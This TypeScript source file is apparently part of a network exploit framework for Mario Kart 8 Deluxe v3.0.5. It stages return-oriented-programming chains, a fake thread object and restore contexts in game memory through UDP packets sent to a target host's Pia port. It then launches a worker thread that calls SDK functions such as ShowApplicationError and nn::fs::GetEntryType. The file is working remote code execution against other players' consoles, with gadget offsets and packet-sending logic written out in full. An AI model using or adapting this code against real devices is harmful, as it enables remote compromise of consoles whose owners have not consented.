/**
 * MK8DX v3.0.5 thread/ROP bridge prototype — milestone 2.
 *
 * Provides a safe two-argument native FS call primitive and a persistent
 * worker loop through the SDK context-restore gadget.  Three build modes:
 *
 *   - "fs-loop" (bridge-cli default):
 *       GetEntryType(fsOut,"content:/") -> ShowApplicationError(appError)
 *       -> restore loopContext -> persistent loop:
 *            GetEntryType(fsOut,"content:/") -> SleepThread(10 ms) -> restore loopContext
 *   - "diagnostic" (opt-in bisect mode via MK8DX_BRIDGE_MODE):
 *       ShowApplicationError(appError)                  [visible checkpoint 1]
 *       -> restore fsContext -> GetEntryType(fsOut,"content:/")
 *       -> ShowApplicationError(appError)              [visible checkpoint 2]
 *       -> restore loopContext -> persistent loop
 *   - "show-only":
 *       ShowApplicationError(appError) -> SleepThread(INT64_MAX)
 *
 * All targets are C-off against main_305_unpacked.nso / sdk_unpacked.nso:
 *   - launcher main+0x573a90 -> CreateThread/StartThread(entry=main+0x573728,
 *     arg=obj) -> entry calls vtable[+0x10](obj) -> restore-context sdk+0x39cc5c.
 *   - call gadget sdk+0x39a068: `mov x0,x19; blr x20; ...`.
 *   - ShowApplicationError sdk+0x11a770, GetEntryType sdk+0x4ff30,
 *     SleepThread sdk+0x904f8, restore-context sdk+0x39cc5c.
 *
 * The two-argument GetEntryType call is set up by restore-context:
 * x1=fsPath ("content:/"), x19=fsOut, x20=GetEntryType, SP/PC from the
 * context; the call gadget overwrites x0=x19 so GetEntryType(fsOut,
 * "content:/") is called.  The path MUST be mount-prefixed (`<mount>:/...`):
 * nn::fs::detail::GetMountName aborts on a bare "/" path (C-off sdk+0x4e574
 * -> AbortImpl), which is what caused the first hardware crash.  `content` is
 * mounted from RomFS by main+0x60abe8 (MountRom("content", ...)).
 *   - ShowApplicationError sdk+0x11a770, GetEntryType sdk+0x4ff30,
 *
 * Stack-direction rule: normal callees grow SP downward.  All ROP chains
 * (rop0/rop1/loopRop at the bottom of the staged region) sit BELOW the staged
 * contexts/APP_ERR/path/fsOut data, so callee stack growth cannot overwrite
 * anything still needed after a call.  The verified zero run
 * main+0x129a943..main+0x129d000 leaves ~0x16fd bytes of safe downward stack
 * below the lowest staged ROP SP (main+0x129c040).
 *
 * The worker thread's own CreateThread stack is allocated by the game
 * allocator via main+0x573a90 (S[0]=0, S[8]=0; Pia init clears the
 * 0x13406a8 flag that would skip the stack allocation).
 *
 * v3.0.5-only: main+0x573a90 main-code offsets shift on v3.0.4 by -0x18 and
 * are unverified there.  The caller passes a runtime profile so the Switch 2
 * BC sdk_base delta (currently +0xf3e0000 on fw 23.5.0; calibrate for 23.0.1)
 * is applied automatically to every SDK target.
 */

import { MAX_DISPLAY_TEXT_BYTES, SURVIVABLE_PACKET_GAP_MS } from "../../core/constants.ts";
import { checkU64 } from "../../core/check.ts";
import { buildApplicationErrorArg } from "../../core/error_arg.ts";
import { delay, type Logger } from "../../core/logger.ts";
import type { UdpSocket } from "../../core/udp.ts";
import type { ResolvedExploitOptions } from "../../options.ts";
import type { VersionProfile } from "../types.ts";
import { V305_PROFILE } from "../v305/profile.ts";
import {
  buildV304B1Packet,
  buildV304B1SurvivableCallPayload,
  buildV304B1SurvivableWritePayload,
  type V304B1BuildResult
} from "./rop.ts";

export type V305BridgeMode = "diagnostic" | "fs-loop" | "show-only";

/** Main-relative offsets derived from main_305_unpacked.nso (C-off). */
export const V305_BRIDGE_MAIN_OFFSETS = {
  /** Object-only thread launcher wrapper (`TaskThread`-style start). */
  threadLauncher: 0x573a90,
  /** `str x20,[x19]; ldp x29,x30,[sp,#0x10]; ldp x20,x19,[sp],#0x20; ret`. */
  storeX20: 0x73c40,
  /** Scratch base; the bridge uses the verified zero run main+0x129b000..main+0x129d000. */
  scratch: 0x129b000
} as const;

/** SDK-relative offsets (SDK binary byte-identical on v3/v4; sdk_base is runtime-resolved). */
export const V305_BRIDGE_SDK_OFFSETS = {
  /** Restore context gadget: loads x2..x30, x0/x1, SP, PC from [x0]. */
  restoreContext: 0x39cc5c,
  /** `mov x0,x19; blr x20; mov w0,#1; ldp x29,x30,[sp,#0x10]; ldp x20,x19,[sp],#0x20; ret`. */
  callGadget: 0x39a068,
  /** `b .` fallback park loop. */
  parkLoop: 0x23794,
  /** nn::err::ShowApplicationError(ApplicationErrorArg const&). */
  showApplicationError: 0x11a770,
  /** nn::os::SleepThread(nn::TimeSpan) — pacing for the persistent loop. */
  sleepThread: 0x904f8,
  /** nn::fs::GetEntryType(DirectoryEntryType*, const char*). */
  getEntryType: 0x4ff30
} as const;

/**
 * Scratch layout relative to main+0x129b000.  Verified zero run:
 * main+0x129a943..main+0x129d000 (0x26bd bytes).
 *   [0x1040,0x1080) rop0 — initial show-only/diagnostic chain (0x40)
 *   [0x1080,0x10e0) rop1 — fs-first smoke chain / diagnostic FS+Show chain (0x60)
 *   [0x10e0,0x1140) loopRop — persistent GetEntryType -> SleepThread loop (0x60)
 *   [0x1140,0x1980) ApplicationErrorArg stores (0x840; <=36-byte text budget)
 *   [0x1980,0x1b90) fake thread object / initial context (0x210)
 *   [0x1b90,0x1da0) fsContext (diagnostic only, 0x210)
 *   [0x1da0,0x1fb0) loopContext / persistent loop state (0x210)
 *   [0x1fb0,0x1fc8) fake vtable (only +0x10 populated)
 *   [0x1fc8,0x1fd0) thread name "mk8dxbr\0"
 *   [0x1fd0,0x1fe8) stack meta S (S[0], S[8], S[0x10] byte)
 *   [0x1fe8,0x1ff8) NUL-terminated FS path "content:/\0" (two qwords)
 *   [0x1ff8,0x2000) DirectoryEntryType output slot
 */
export const V305_BRIDGE_LAYOUT = {
  rop0: 0x1040,
  rop1: 0x1080,
  loopRop: 0x10e0,
  appError: 0x1140,
  object: 0x1980,
  fsContext: 0x1b90,
  loopContext: 0x1da0,
  vtable: 0x1fb0,
  threadName: 0x1fc8,
  stackMeta: 0x1fd0,
  fsPath: 0x1fe8,
  fsOut: 0x1ff8,
  windowSize: 0x2000
} as const;

/** Byte offsets inside the initial context / fake thread object at layout.object. */
export const V305_BRIDGE_OBJECT_OFFSETS = {
  /** Fake vtable pointer, also new x0 after restore (unused by call gadget). */
  vtable: 0x00,
  /** Restore-context x1 = FS path pointer for GetEntryType (unused by launcher). */
  x1: 0x08,
  /** Thread name pointer (also new x4 after restore). */
  threadName: 0x20,
  /** Stack meta S pointer (also new x6 after restore). */
  stackMeta: 0x30,
  /** Priority passed to CreateThread/SetThreadPriority (also new x8). */
  priority: 0x40,
  /** Stack size passed to CreateThread (also new x9). */
  stackSize: 0x48,
  /** Qword whose high 32 bits (+0x54) select the 6-arg CreateThread overload. */
  coreArg: 0x50,
  /** Context-restore x19 = call target argument / directory-type output ptr. */
  x19: 0x98,
  /** Context-restore x20 = call target function pointer. */
  x20: 0xa0,
  /** Context-restore SP. */
  sp: 0xf8,
  /** Context-restore PC. */
  pc: 0x100,
  /** Size of the context image read by the SDK restore gadget (through d31). */
  contextBytes: 0x210
} as const;

/** Byte offsets inside the fs/loop context objects at layout.fsContext/loopContext. */
export const V305_BRIDGE_CONTEXT_OFFSETS = {
  x1: 0x08,
  x19: 0x98,
  x20: 0xa0,
  sp: 0xf8,
  pc: 0x100
} as const;

/** Qword offsets inside the staged ROP chains. */
export const V305_BRIDGE_ROP_OFFSETS = {
  /** Generic call-gadget frame slots at chain offsets 0x00/0x08/0x18/0x20/0x28/0x38. */
  frame0X20: 0x00,
  frame0X19: 0x08,
  frame0X30: 0x18,
  frame1X20: 0x20,
  frame1X19: 0x28,
  frame1X30: 0x38
} as const;

export const V305_BRIDGE_THREAD_NAME = "mk8dxbr";
export const V305_BRIDGE_THREAD_NAME_QWORD = Buffer.from(`${V305_BRIDGE_THREAD_NAME}\0`, "ascii").readBigUInt64LE(0);
export const V305_BRIDGE_FS_SMOKE_PATH = "content:/";
export const V305_BRIDGE_FS_SMOKE_PATH_QWORDS: readonly [bigint, bigint] = (() => {
  const bytes = Buffer.alloc(16);
  bytes.write(V305_BRIDGE_FS_SMOKE_PATH, 0, "ascii");
  return [bytes.readBigUInt64LE(0), bytes.readBigUInt64LE(8)] as const;
})();
export const V305_BRIDGE_PRIORITY = 0x10;
export const V305_BRIDGE_THREAD_STACK_SIZE = 0x4000;
/** 10 ms pacing between persistent GetEntryType iterations (100 Hz). */
export const V305_BRIDGE_LOOP_SLEEP_NS = 10_000_000n;
/** Fallback sleep in show-only mode (292 years). */
export const V305_BRIDGE_FOREVER_NS = 0x7fffffffffffffffn;
/** High 32 bits of the qword at obj+0x50 are w6 at obj+0x54 = 0x80000000. */
export const V305_BRIDGE_CORE_QWORD = 0x8000000000000000n;

export interface V305BridgeBuildOptions {
  mode?: V305BridgeMode;
}

export interface V305BridgeWrite {
  label: string;
  /** Offset relative to main scratch base main+0x129b000 (layout offset). */
  layoutOffset: number;
  /** Main-relative address written by the V3-A clean-write packet. */
  mainRelativeOffset: bigint;
  /** Absolute address targeted by the V3-A clean-write packet. */
  address: bigint;
  value: bigint;
  buildResult: V304B1BuildResult;
  packet: Buffer;
}

export interface V305BridgePlan {
  mode: V305BridgeMode;
  profile: VersionProfile;
  mainBase: bigint;
  sdkBase: bigint;
  scratchRelative: bigint;
  scratchAbs: bigint;
  rop0Abs: bigint;
  rop1Abs: bigint;
  loopRopAbs: bigint;
  appErrorAbs: bigint;
  objectAbs: bigint;
  fsContextAbs: bigint;
  loopContextAbs: bigint;
  vtableAbs: bigint;
  threadNameAbs: bigint;
  stackMetaAbs: bigint;
  fsPathAbs: bigint;
  fsOutAbs: bigint;
  threadStackSize: number;
  threadLauncherAbs: bigint;
  restoreContextAbs: bigint;
  callGadgetAbs: bigint;
  parkLoopAbs: bigint;
  showApplicationErrorAbs: bigint;
  sleepThreadAbs: bigint;
  getEntryTypeAbs: bigint;
  appErrorStores: Array<{ offset: number; value: bigint }>;
  writes: V305BridgeWrite[];
  stagingPackets: Buffer[];
  threadLaunchResult: V304B1BuildResult;
  threadLaunchPacket: Buffer;
  totalPackets: number;
}

/**
 * Build the complete pure v3.0.5 milestone-2 plan.  `mode` selects the smoke
 * chain variant while keeping the same scratch layout and launch packet.
 */
export function buildV305BridgePlan(
  text: string,
  mainBase: bigint,
  profile: VersionProfile = V305_PROFILE,
  options: V305BridgeBuildOptions = {}
): V305BridgePlan {
  const mode = options.mode ?? "fs-loop";
  if (mode !== "diagnostic" && mode !== "fs-loop" && mode !== "show-only") {
    throw new Error(`Unknown v3.0.5 thread bridge mode: ${String(mode)}`);
  }
  if (profile.chain !== "v304-b1-rop") {
    throw new Error(`v3.0.5 thread bridge requires a v3 B-1 profile, got ${profile.id} (${profile.chain})`);
  }
  if (profile.id !== "3.0.5") {
    throw new Error(
      `v3.0.5 thread bridge prototype only supports profile 3.0.5; profile ${profile.id} has unverified ` +
        "main+0x573a90/main+0x573728 thread-wrapper offsets"
    );
  }
  if (profile.offsets.scratch !== V305_BRIDGE_MAIN_OFFSETS.scratch) {
    throw new Error(
      `v3.0.5 thread bridge expects scratch main+0x${V305_BRIDGE_MAIN_OFFSETS.scratch.toString(16)}, ` +
        `got main+0x${profile.offsets.scratch.toString(16)}`
    );
  }
  checkU64(mainBase, "mainBase");
  if ((mainBase & 0xfffn) !== 0n) {
    throw new RangeError(
      `v3.0.5 thread bridge requires a page-aligned mainBase (worker stack derivation), got 0x${mainBase.toString(16)}`
    );
  }
  const appErrorBuild = buildApplicationErrorArg(text);
  if (appErrorBuild.textBytes.length > MAX_DISPLAY_TEXT_BYTES) {
    throw new RangeError(
      `v3.0.5 thread bridge supports at most ${MAX_DISPLAY_TEXT_BYTES} ASCII bytes, got ${appErrorBuild.textBytes.length}`
    );
  }
  for (const store of appErrorBuild.stores) {
    if (store.offset < 0 || V305_BRIDGE_LAYOUT.appError + store.offset + 8 > V305_BRIDGE_LAYOUT.object) {
      throw new RangeError(
        `ApplicationErrorArg store offset 0x${store.offset.toString(16)} would overlap the bridge object ` +
          `at layout+0x${V305_BRIDGE_LAYOUT.object.toString(16)}`
      );
    }
  }

  const scratchRelative = BigInt(V305_BRIDGE_MAIN_OFFSETS.scratch);
  const scratchAbs = checkU64(mainBase + scratchRelative, "v3.0.5 bridge scratch");
  const sdkBase = checkU64(mainBase + BigInt(profile.sdkBaseFromMain), "v3.0.5 bridge sdk base");
  const atLayout = (layoutOffset: number): bigint => {
    if (
      !Number.isInteger(layoutOffset) ||
      layoutOffset < 0 ||
      layoutOffset + 8 > V305_BRIDGE_LAYOUT.windowSize
    ) {
      throw new RangeError(`v3.0.5 thread bridge layout offset 0x${layoutOffset.toString(16)} out of scratch window`);
    }
    return scratchAbs + BigInt(layoutOffset);
  };

  const rop0Abs = atLayout(V305_BRIDGE_LAYOUT.rop0);
  const rop1Abs = atLayout(V305_BRIDGE_LAYOUT.rop1);
  const loopRopAbs = atLayout(V305_BRIDGE_LAYOUT.loopRop);
  const appErrorAbs = atLayout(V305_BRIDGE_LAYOUT.appError);
  const objectAbs = atLayout(V305_BRIDGE_LAYOUT.object);
  const fsContextAbs = atLayout(V305_BRIDGE_LAYOUT.fsContext);
  const loopContextAbs = atLayout(V305_BRIDGE_LAYOUT.loopContext);
  const vtableAbs = atLayout(V305_BRIDGE_LAYOUT.vtable);
  const threadNameAbs = atLayout(V305_BRIDGE_LAYOUT.threadName);
  const stackMetaAbs = atLayout(V305_BRIDGE_LAYOUT.stackMeta);
  const fsPathAbs = atLayout(V305_BRIDGE_LAYOUT.fsPath);
  const fsOutAbs = atLayout(V305_BRIDGE_LAYOUT.fsOut);

  const threadLauncherAbs = checkU64(
    mainBase + BigInt(V305_BRIDGE_MAIN_OFFSETS.threadLauncher),
    "v3.0.5 thread launcher"
  );
  const restoreContextAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.restoreContext),
    "v3.0.5 restore-context gadget"
  );
  const callGadgetAbs = checkU64(sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.callGadget), "v3.0.5 call gadget");
  const parkLoopAbs = checkU64(sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.parkLoop), "v3.0.5 park loop");
  const showApplicationErrorAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.showApplicationError),
    "v3.0.5 ShowApplicationError"
  );
  const sleepThreadAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.sleepThread),
    "v3.0.5 SleepThread"
  );
  const getEntryTypeAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.getEntryType),
    "v3.0.5 GetEntryType"
  );

  const writes: V305BridgeWrite[] = [];
  const pushWrite = (layoutOffset: number, value: bigint, label: string): void => {
    if ((layoutOffset & 7) !== 0) {
      throw new RangeError(`v3.0.5 thread bridge write offset 0x${layoutOffset.toString(16)} is not 8-byte aligned`);
    }
    const mainRelativeOffset = BigInt(V305_BRIDGE_MAIN_OFFSETS.scratch) + BigInt(layoutOffset);
    const address = atLayout(layoutOffset);
    const checkedValue = checkU64(value, `v3.0.5 bridge write ${label}`);
    const buildResult = buildV304B1SurvivableWritePayload(mainBase, checkedValue, mainRelativeOffset, { profile });
    writes.push({
      label,
      layoutOffset,
      mainRelativeOffset,
      address,
      value: checkedValue,
      buildResult,
      packet: buildV304B1Packet(buildResult.payload)
    });
  };
  const ropWrite = (chainBase: number, frameOffset: number, value: bigint, label: string): void => {
    pushWrite(chainBase + frameOffset, value, label);
  };
  const writeCallFrame = (
    chainBase: number,
    frameBase: number,
    x20: bigint,
    x19: bigint,
    label: string
  ): void => {
    ropWrite(chainBase, frameBase + V305_BRIDGE_ROP_OFFSETS.frame0X20, x20, `${label} x20`);
    ropWrite(chainBase, frameBase + V305_BRIDGE_ROP_OFFSETS.frame0X19, x19, `${label} x19`);
    ropWrite(chainBase, frameBase + V305_BRIDGE_ROP_OFFSETS.frame0X30, callGadgetAbs, `${label} x30=call gadget`);
  };

  // 1) ApplicationErrorArg words for the worker-thread ShowApplicationError smoke test.
  for (const store of appErrorBuild.stores) {
    pushWrite(
      V305_BRIDGE_LAYOUT.appError + store.offset,
      store.value,
      `ApplicationErrorArg+0x${store.offset.toString(16)}`
    );
  }

  // 2) Fake vtable: [vtable+0x10] = SDK restore-context gadget.
  pushWrite(
    V305_BRIDGE_LAYOUT.vtable + 0x10,
    restoreContextAbs,
    "fake vtable[+0x10]=restore-context"
  );

  // 3) NUL-terminated thread name (8 bytes including NUL).
  pushWrite(V305_BRIDGE_LAYOUT.threadName, V305_BRIDGE_THREAD_NAME_QWORD, "thread name");

  // 4) Stack meta S: zero ThreadType and stack slots so main+0x573a90
  // allocates a fresh ThreadType and stack block from the game allocator.
  pushWrite(V305_BRIDGE_LAYOUT.stackMeta + 0x00, 0n, "stackMeta[0]=ThreadType slot reset");
  pushWrite(V305_BRIDGE_LAYOUT.stackMeta + 0x08, 0n, "stackMeta[8]=stack slot reset (allocator path)");

  const usesFs = mode === "diagnostic" || mode === "fs-loop";
  if (usesFs) {
    // 5) Smoke-test FS path ("content:/", mount-prefixed) and DirectoryEntryType slot.
    pushWrite(
      V305_BRIDGE_LAYOUT.fsPath,
      V305_BRIDGE_FS_SMOKE_PATH_QWORDS[0],
      "fsPath low qword"
    );
    pushWrite(
      V305_BRIDGE_LAYOUT.fsPath + 0x08,
      V305_BRIDGE_FS_SMOKE_PATH_QWORDS[1],
      "fsPath high qword"
    );
    pushWrite(V305_BRIDGE_LAYOUT.fsOut, 0n, "fsOut reset");
  }

  const objAt = (offset: number) => V305_BRIDGE_LAYOUT.object + offset;
  const obj = V305_BRIDGE_OBJECT_OFFSETS;
  const ctx = V305_BRIDGE_CONTEXT_OFFSETS;

  const writeLauncherObject = (x1: bigint | null, x19: bigint, x20: bigint, sp: bigint): void => {
    pushWrite(objAt(obj.vtable), vtableAbs, "object+0x00 vtable");
    if (x1 !== null) {
      pushWrite(objAt(obj.x1), x1, "object+0x08 restore x1=fsPath");
    }
    pushWrite(objAt(obj.threadName), threadNameAbs, "object+0x20 thread name ptr");
    pushWrite(objAt(obj.stackMeta), stackMetaAbs, "object+0x30 stack meta ptr");
    pushWrite(objAt(obj.priority), BigInt(V305_BRIDGE_PRIORITY), "object+0x40 priority");
    pushWrite(objAt(obj.stackSize), BigInt(V305_BRIDGE_THREAD_STACK_SIZE), "object+0x48 stack size");
    pushWrite(objAt(obj.coreArg), V305_BRIDGE_CORE_QWORD, "object+0x54 w6=0x80000000");
    pushWrite(objAt(obj.x19), x19, "object+0x98 restore x19");
    pushWrite(objAt(obj.x20), x20, "object+0xa0 restore x20");
    pushWrite(objAt(obj.sp), sp, "object+0xf8 restore SP");
    pushWrite(objAt(obj.pc), callGadgetAbs, "object+0x100 restore PC=call gadget");
  };

  const writeFsContext = (ctxBase: number, sp: bigint, label: string): void => {
    pushWrite(
      ctxBase + ctx.x1,
      fsPathAbs,
      `${label}+0x08 x1=fsPath`
    );
    pushWrite(ctxBase + ctx.x19, fsOutAbs, `${label}+0x98 x19=fsOut`);
    pushWrite(ctxBase + ctx.x20, getEntryTypeAbs, `${label}+0xa0 x20=GetEntryType`);
    pushWrite(ctxBase + ctx.sp, sp, `${label}+0xf8 SP`);
    pushWrite(ctxBase + ctx.pc, callGadgetAbs, `${label}+0x100 PC=call gadget`);
  };

  const writeLoopRop = (): void => {
    writeCallFrame(V305_BRIDGE_LAYOUT.loopRop, 0x00, sleepThreadAbs, V305_BRIDGE_LOOP_SLEEP_NS, "loop ROP after FS");
    writeCallFrame(
      V305_BRIDGE_LAYOUT.loopRop,
      V305_BRIDGE_ROP_OFFSETS.frame1X20,
      restoreContextAbs,
      loopContextAbs,
      "loop ROP after Sleep"
    );
  };

  if (mode === "show-only") {
    // Initial worker call from the launcher object context:
    // ShowApplicationError(appError) -> SleepThread(forever).
    // rop0 is the continuation consumed after ShowApplicationError returns.
    writeCallFrame(
      V305_BRIDGE_LAYOUT.rop0,
      0x00,
      sleepThreadAbs,
      V305_BRIDGE_FOREVER_NS,
      "show-only after ShowApp"
    );
    writeLauncherObject(null, appErrorAbs, showApplicationErrorAbs, rop0Abs);
  } else if (mode === "fs-loop") {
    // Initial call: GetEntryType(fsOut,"/") -> ShowApplicationError(appError) -> restore loopContext.
    writeCallFrame(
      V305_BRIDGE_LAYOUT.rop1,
      0x00,
      showApplicationErrorAbs,
      appErrorAbs,
      "smoke ROP after FS"
    );
    writeCallFrame(
      V305_BRIDGE_LAYOUT.rop1,
      V305_BRIDGE_ROP_OFFSETS.frame1X20,
      restoreContextAbs,
      loopContextAbs,
      "smoke ROP after ShowApp"
    );
    writeLoopRop();
    writeLauncherObject(fsPathAbs, fsOutAbs, getEntryTypeAbs, rop1Abs);
    writeFsContext(V305_BRIDGE_LAYOUT.loopContext, loopRopAbs, "loopContext");
  } else {
    // diagnostic: ShowApp -> restore fsContext -> GetEntryType -> ShowApp -> restore loopContext.
    writeCallFrame(
      V305_BRIDGE_LAYOUT.rop0,
      0x00,
      restoreContextAbs,
      fsContextAbs,
      "diag ROP after ShowApp#1"
    );
    writeCallFrame(
      V305_BRIDGE_LAYOUT.rop1,
      0x00,
      showApplicationErrorAbs,
      appErrorAbs,
      "diag ROP after FS"
    );
    writeCallFrame(
      V305_BRIDGE_LAYOUT.rop1,
      V305_BRIDGE_ROP_OFFSETS.frame1X20,
      restoreContextAbs,
      loopContextAbs,
      "diag ROP after ShowApp#2"
    );
    writeLoopRop();
    writeLauncherObject(fsPathAbs, appErrorAbs, showApplicationErrorAbs, rop0Abs);
    writeFsContext(V305_BRIDGE_LAYOUT.fsContext, rop1Abs, "fsContext");
    writeFsContext(V305_BRIDGE_LAYOUT.loopContext, loopRopAbs, "loopContext");
  }

  const threadLaunchResult = buildV304B1SurvivableCallPayload(
    mainBase,
    V305_BRIDGE_MAIN_OFFSETS.threadLauncher,
    objectAbs,
    { profile }
  );
  const threadLaunchPacket = buildV304B1Packet(threadLaunchResult.payload);

  return {
    mode,
    profile,
    mainBase,
    sdkBase,
    scratchRelative,
    scratchAbs,
    rop0Abs,
    rop1Abs,
    loopRopAbs,
    appErrorAbs,
    objectAbs,
    fsContextAbs,
    loopContextAbs,
    vtableAbs,
    threadNameAbs,
    stackMetaAbs,
    fsPathAbs,
    fsOutAbs,
    threadStackSize: V305_BRIDGE_THREAD_STACK_SIZE,
    threadLauncherAbs,
    restoreContextAbs,
    callGadgetAbs,
    parkLoopAbs,
    showApplicationErrorAbs,
    sleepThreadAbs,
    getEntryTypeAbs,
    appErrorStores: appErrorBuild.stores.map((store) => ({ offset: store.offset, value: store.value })),
    writes,
    stagingPackets: writes.map((write) => write.packet),
    threadLaunchResult,
    threadLaunchPacket,
    totalPackets: writes.length + 1
  };
}

export interface V305BridgeSummary {
  mode: V305BridgeMode;
  packetsSent: number;
  stagingPackets: number;
  callPacketLength: number;
  lastPacketLength: number;
  innerLen: number;
  bodyLen: number;
  rawLen: number;
  scratch: bigint;
  scratchRelative: bigint;
  callTarget: bigint;
  callArg: bigint;
  stores: Array<{ offset: number; value: bigint }>;
  callResult: V304B1BuildResult;
  objectAbs?: bigint;
  loopContextAbs?: bigint;
  fsPathAbs?: bigint;
  fsOutAbs?: bigint;
  rop0Abs?: bigint;
  rop1Abs?: bigint;
  loopRopAbs?: bigint;
  getEntryTypeAbs?: bigint;
}

/**
 * Send the milestone-2 bridge staging V3-A packets (one qword per packet with
 * the clean-return 100 ms gap) and finally the V3-B thread-launch packet.
 */
export async function sendV305ThreadBridgePackets(
  options: ResolvedExploitOptions,
  profile: VersionProfile,
  socketB: UdpSocket,
  mainBase: bigint,
  logger: Logger,
  stageLabel = "[5/6]",
  delayFn: (ms: number) => Promise<void> = delay,
  mode: V305BridgeMode = "fs-loop"
): Promise<V305BridgeSummary> {
  const plan = buildV305BridgePlan(options.text, mainBase, profile, { mode });
  logger.info(
    `${stageLabel} v3.0.5 thread bridge milestone 2 (${mode}): staging ${plan.writes.length} V3-A clean-write qwords at ` +
      `scratch main+0x${plan.scratchRelative.toString(16)} (zero run main+0x129b000..+0x2000), then one V3-B call to ` +
      `thread launcher main+0x${V305_BRIDGE_MAIN_OFFSETS.threadLauncher.toString(16)} with x0=` +
      `0x${plan.objectAbs.toString(16)}...`
  );
  logger.debug(
    `${stageLabel} bridge addresses: rop0=0x${plan.rop0Abs.toString(16)} rop1=0x${plan.rop1Abs.toString(16)} ` +
      `loopRop=0x${plan.loopRopAbs.toString(16)} appErr=0x${plan.appErrorAbs.toString(16)} ` +
      `obj=0x${plan.objectAbs.toString(16)} fsCtx=0x${plan.fsContextAbs.toString(16)} ` +
      `loopCtx=0x${plan.loopContextAbs.toString(16)} vtable=0x${plan.vtableAbs.toString(16)} ` +
      `name=0x${plan.threadNameAbs.toString(16)} stackMeta=0x${plan.stackMetaAbs.toString(16)} ` +
      `fsPath=0x${plan.fsPathAbs.toString(16)} fsOut=0x${plan.fsOutAbs.toString(16)} ` +
      `workerStackSize=0x${plan.threadStackSize.toString(16)} sdkBase=0x${plan.sdkBase.toString(16)}`
  );
  logger.debug(
    `${stageLabel} bridge worker chain (${mode}): GetEntryType=0x${plan.getEntryTypeAbs.toString(16)}(` +
      `fsOut, ${JSON.stringify(V305_BRIDGE_FS_SMOKE_PATH)}); ShowApplicationError=` +
      `0x${plan.showApplicationErrorAbs.toString(16)}; restoreContext=0x${plan.restoreContextAbs.toString(16)}; ` +
      `callGadget=0x${plan.callGadgetAbs.toString(16)}; SleepThread=0x${plan.sleepThreadAbs.toString(16)} ` +
      `(pacing=${V305_BRIDGE_LOOP_SLEEP_NS.toString()} ns)`
  );
  logger.debug(
    `${stageLabel} note: fsPath must be mount-prefixed (content:/); bare "/" makes nn::fs::GetMountName abort`
  );

  for (let i = 0; i < plan.writes.length; i += 1) {
    const write = plan.writes[i];
    await socketB.send(write.packet, options.piaPort, options.targetHost);
    logger.debug(
      `${stageLabel} bridge V3-A ${i + 1}/${plan.writes.length}: ${write.label} = ` +
        `0x${write.value.toString(16)} -> 0x${write.address.toString(16)} ` +
        `(layout+0x${write.layoutOffset.toString(16)}, main+0x${write.mainRelativeOffset.toString(16)}), ` +
        `raw=0x${write.packet.length.toString(16)}`
    );
    await delayFn(SURVIVABLE_PACKET_GAP_MS);
  }

  await socketB.send(plan.threadLaunchPacket, options.piaPort, options.targetHost);
  const criterion =
    mode === "diagnostic"
      ? `Success criterion (diagnostic): the Error applet should appear TWICE with ${JSON.stringify(options.text)}. ` +
        "Applet #1 proves thread launch/context restore/ShowApplicationError from the worker. After dismissal, " +
        `GetEntryType(fsOut, ${JSON.stringify(V305_BRIDGE_FS_SMOKE_PATH)}) runs before applet #2; if applet #2 appears, ` +
        "the two-argument FS call returned normally. After applet #2 dismissal the worker enters the persistent " +
        "GetEntryType + SleepThread loop."
      : mode === "show-only"
        ? `Success criterion (show-only): the Error applet should appear once with ${JSON.stringify(options.text)}, ` +
          "proving thread launch/context restore/ShowApplicationError; the worker then sleeps until game exit."
        : `Success criterion (fs-loop): worker thread calls nn::fs::GetEntryType(fsOut, ` +
          `${JSON.stringify(V305_BRIDGE_FS_SMOKE_PATH)}) once, then displays the Error applet with ` +
          `${JSON.stringify(options.text)}; after dismissal it enters the persistent GetEntryType + ` +
          `${V305_BRIDGE_LOOP_SLEEP_NS.toString()} ns SleepThread loop (~100 Hz) while the game UI stays responsive.`;
  logger.info(
    `${stageLabel} Sent V3-B thread-launch B-1 packet from ${socketB.boundAddress()} to ` +
      `${options.targetHost}:${options.piaPort} (raw=0x${plan.threadLaunchPacket.length.toString(16)}): ` +
      `main+0x${V305_BRIDGE_MAIN_OFFSETS.threadLauncher.toString(16)}(obj=0x${plan.objectAbs.toString(16)}). ${criterion}`
  );
  await delayFn(options.waitMs);

  return {
    mode,
    packetsSent: plan.totalPackets,
    stagingPackets: plan.writes.length,
    callPacketLength: plan.threadLaunchPacket.length,
    lastPacketLength: plan.threadLaunchPacket.length,
    innerLen: plan.threadLaunchResult.innerLen,
    bodyLen: plan.threadLaunchResult.bodyLen,
    rawLen: plan.threadLaunchResult.rawLen,
    scratch: plan.scratchAbs,
    scratchRelative: plan.scratchRelative,
    callTarget: plan.threadLauncherAbs,
    callArg: plan.objectAbs,
    stores: plan.writes.map((write) => ({ offset: write.layoutOffset, value: write.value })),
    callResult: plan.threadLaunchResult,
    objectAbs: plan.objectAbs,
    loopContextAbs: plan.loopContextAbs,
    fsPathAbs: plan.fsPathAbs,
    fsOutAbs: plan.fsOutAbs,
    rop0Abs: plan.rop0Abs,
    rop1Abs: plan.rop1Abs,
    loopRopAbs: plan.loopRopAbs,
    getEntryTypeAbs: plan.getEntryTypeAbs
  };
}
